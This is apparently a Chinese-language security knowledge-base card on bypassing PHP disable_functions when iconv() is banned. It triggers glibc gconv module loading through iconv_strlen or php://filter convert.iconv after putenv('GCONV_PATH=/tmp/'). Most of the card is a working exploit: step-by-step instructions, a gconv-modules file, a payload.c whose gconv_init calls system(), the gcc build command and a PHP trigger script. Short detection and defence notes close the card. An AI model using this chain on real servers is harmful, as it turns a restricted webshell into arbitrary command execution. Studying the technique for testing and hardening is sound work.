---
id: web-php-rce-iconv-strlen-filter-convert-gconv-bypass
title: iconv 被禁用时的 GCONV_PATH 绕过：用 iconv_strlen 或 php://filter convert.iconv 触发 gconv 模块加载 RCE
type: scenario
domain: web
path: web/php/rce
technique: php-iconv-strlen-filter-convert-gconv-path-bypass
tags:
- php
- rce
- disable-functions
- bypass
- iconv
- gconv
- glibc
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V959
  verified_at: '2026-11-18T07:16:55+08:00'
  notes: 已对照全文与图01-07核对：php_if_iconv→php_iconv_string→iconv_open(iconv.c:630)、__gconv_read_conf/_pthread_once、__gconv_find_shlib 中 payload.so 路径与 __libc_dlopen_mode、iconv_strlen 内部 iconv.c:747 iconv_open(GENERIC_SUPERSET_NAME,enc) 均与图片一致；gconv-modules/payload.c/1.php 与原文一致。dedup_review 成立：既有卡要求 iconv() 可用并用 iconv("PWNKIT"...) 触发，本卡针对 disable_functions=iconv，触发入口改为 iconv_strlen/php://filter，二者为同一 glibc gconv 下游链的不同入口，保留为变体卡合理(likely_duplicate 0.926)。已修正：函数名 php_if_iconv_strlen→zif_iconv_strlen/php_iconv_strlen；结论"实测打通"改为按原文表述(预期解+gdb确认iconv_strlen走到iconv_open)。php7.2.24 为环境版本非受影响区间，未设置 versions。未实测。
url: /docs/web/php/rce/web-php-rce-iconv-strlen-filter-convert-gconv-bypass/
draft: false
kb_aliases:
- iconv_strlen bypass disable_functions
- php://filter convert.iconv RCE
- GCONV_PATH iconv_strlen
- disable_functions
- gconv 模块加载绕过
- putenv GCONV_PATH 替代触发
---

## 一句话结论

`disable_functions` 把 `iconv` 禁掉并不代表 GCONV_PATH 绕过失效：PHP iconv 扩展里 `iconv_strlen`（以及 `php://filter` 的 `convert.iconv`）同样调用 glibc `iconv_open`，走 `__gconv_read_conf → __gconv_find_shlib → __libc_dlopen_mode` 加载 `GCONV_PATH` 目录下的恶意 gconv 模块并执行 `gconv_init`；只要 `putenv` 可用且 `iconv_strlen`/filter 未被禁，上传 `gconv-modules` 与 `payload.so` 后用 `putenv("GCONV_PATH=/tmp/"); iconv_strlen("1","payload");` 即可绕过 disable_functions 执行命令。原文在 （php7.2.24，`iconv` 在禁用列表中）把该路线作为预期解，并用 gdb 断点确认 `iconv_strlen` 内部同样走到 `iconv_open` 的 gconv 加载链（图06）。

## 原理

- **禁用粒度是 PHP 函数名**：`disable_functions=iconv` 只拦截对 `iconv()` 的调用；iconv 扩展的其他入口函数和流过滤器不受影响，而它们在实现上都调用同一个 glibc `iconv_open()`。
- **php_if_iconv 的内部路径**：`iconv.c` 用 `PHP_RAW_NAMED_FE(iconv, php_if_iconv, ...)` 注册 `iconv`；`php_if_iconv` 调 `php_iconv_string`，后者执行 `cd = iconv_open(out_charset, in_charset)`，进入 glibc。
- **替代触发入口**：`iconv_strlen` 的实现中，`zif_iconv_strlen` 调用内部函数 `php_iconv_strlen`，后者在 `iconv.c` 中执行 `cd = iconv_open(GENERIC_SUPERSET_NAME, enc)`（enc 来自第二个参数；图06 断点 iconv.c:747 实测）；`php://filter/convert.iconv.<from>/<to>` 在读写流时同样调用 `iconv_open()`。因此 `iconv("payload","UTF-8","whatever")` 被禁时，`iconv_strlen("1","payload")` 或带 `convert.iconv.payload` 的 filter 仍会进入 gconv 加载流程。
- **gconv 加载链（gdb 实测调用栈）**：`php_if_iconv → php_iconv_string → iconv_open → __gconv_open → __gconv_find_transform → find_derivation → gen_steps → __gconv_find_shlib → __libc_dlopen_mode`。断在 `__gconv_read_conf` 可见 `pthread_once` 只读取一次配置；`__gconv_find_shlib` 的寄存器中直接出现 `"/tmp/../../../../../../../../tmp/payload.so"`，随后 `__libc_dlopen_mode` 加载该 .so。
- **为什么能 RCE**：glibc 按 `GCONV_PATH` 下的 `gconv-modules` 声明加载字符集转换模块，`dlopen` 后会调用模块的 `gconv_init()`；把命令执行写在 `gconv_init()` 里，执行发生在 C 层，不受 PHP `disable_functions` 约束。
- **环境限制**：依赖 glibc 的 gconv 机制；macOS 等使用 libiconv 的环境不触发。`putenv` 必须可用，且目标能写入并 dlopen 可控 .so（如 /tmp）。

## 触发条件

- 已获得 PHP 代码执行（webshell、任意文件写+包含等），`disable_functions` 禁用了 `iconv`/`system`/`exec` 等。
- `putenv` 未被禁用；`iconv` 扩展已启用，且 `iconv_strlen` 未被禁用，或存在可使用 `php://filter/convert.iconv` 的读写入口。
- 能通过上传/写文件把 `gconv-modules` 与架构匹配的恶意 `.so` 放到可读可 dlopen 的目录（如 `/tmp`）。
- 目标为 glibc 环境，且 `GCONV_PATH` 生效（同进程内 putenv 即可）。

## 利用步骤

1. 读取 `disable_functions`，确认 `iconv` 被禁而 `iconv_strlen` 仍可用（或 `php://filter` 可用），`putenv` 可用。
2. 编写 `payload.c`：空的 `gconv()` + 在 `gconv_init()` 中执行命令/反弹 shell，`gcc payload.c -o payload.so -shared -fPIC`。
3. 准备 `gconv-modules`，声明 `PAYLOAD//` 与 `INTERNAL//` 的双向模块路径（相对 `GCONV_PATH` 的路径要能解析到 `payload.so`）。
4. 通过上传点/写文件把 `gconv-modules` 与 `payload.so` 写入 `/tmp`。
5. 执行 `putenv("GCONV_PATH=/tmp/"); iconv_strlen("1","payload");`；或 `file_get_contents("php://filter/convert.iconv.payload/UTF-8/resource=/etc/passwd")` 触发。
6. 确认 `gconv_init()` 中的命令执行（写文件/反弹 shell），完成 disable_functions 绕过。

## PoC

`gconv-modules`：

```text
module  PAYLOAD//    INTERNAL    ../../../../../../../../tmp/payload    2
module  INTERNAL    PAYLOAD//    ../../../../../../../../tmp/payload    2
```

`payload.c`：

```c
#include <stdio.h>
#include <stdlib.h>

void gconv() {}

void gconv_init() {
  puts("pwned");
  system("touch /tmp/lfy");
  exit(0);
}
```

触发脚本（`iconv()` 已被禁用，改用 `iconv_strlen`）：

```php
<?php
    putenv("GCONV_PATH=/tmp/");
    // iconv("payload", "UTF-8", "whatever");   // disable_functions 禁用
    iconv_strlen("1", "payload");
?>
```

```bash
gcc payload.c -o payload.so -shared -fPIC   # 模块文件名按 gconv-modules 声明
```

## 变体与关联

- 同一 gconv 加载链、`iconv()` 未被禁用时的直接触发见 [[web-php-rce-iconv-gconv-path-disable-functions-bypass]]；本卡专门覆盖 `iconv()` 被禁后改用 `iconv_strlen`/`php://filter convert.iconv` 的触发条件，PoC 与环境不同。
- `php://filter` 的 `convert.iconv` 也常用于文件包含/反序列化链的编码转换，本卡强调的是它能作为 gconv 模块加载的替代触发点。
- 与 CVE-2021-4034（PwnKit）共用 glibc gconv 模块加载机制，见 [[pentest-privilege-escalation-pkexec-pwnkit-gconv-injection]]；区别是本卡不需要 SUID 程序，仅需 PHP 进程内的 `putenv`。
- 不成立的旁路（原文验证失败，仅作边界参考）：Apache 下 `php` 子进程对 `/proc/self/mem` 无写权限（父进程 root setuid 降权，`/proc/self` 属 root），因此写 `/proc/self/mem` 劫持 GOT 的 bypass 在该环境下失败；php-cli 与低版本 nginx+php-fpm（php<5.6）才可能可用。

## 检测与防御

- 检测：Web 可写目录（尤其 /tmp）出现 `gconv-modules` 与非预期 `.so`；PHP 进程调用 `putenv` 设置 `GCONV_PATH`；`iconv_strlen`/`php://filter convert.iconv` 使用非标准字符集名并伴随新进程或反弹连接。
- 防御：`disable_functions` 除 `iconv` 外同时覆盖 `putenv`、`iconv_strlen`、`mb_convert_encoding` 等可进入 glibc 转换的函数；上传目录不可执行/不可 dlopen，与临时目录隔离；open_basedir 限制；监控动态库落地与 gconv 相关文件。
- 版本加固：升级 PHP/glibc 并跟进官方对 GCONV_PATH 滥用的缓解；限制 webshell 可用的函数与流过滤器组合。
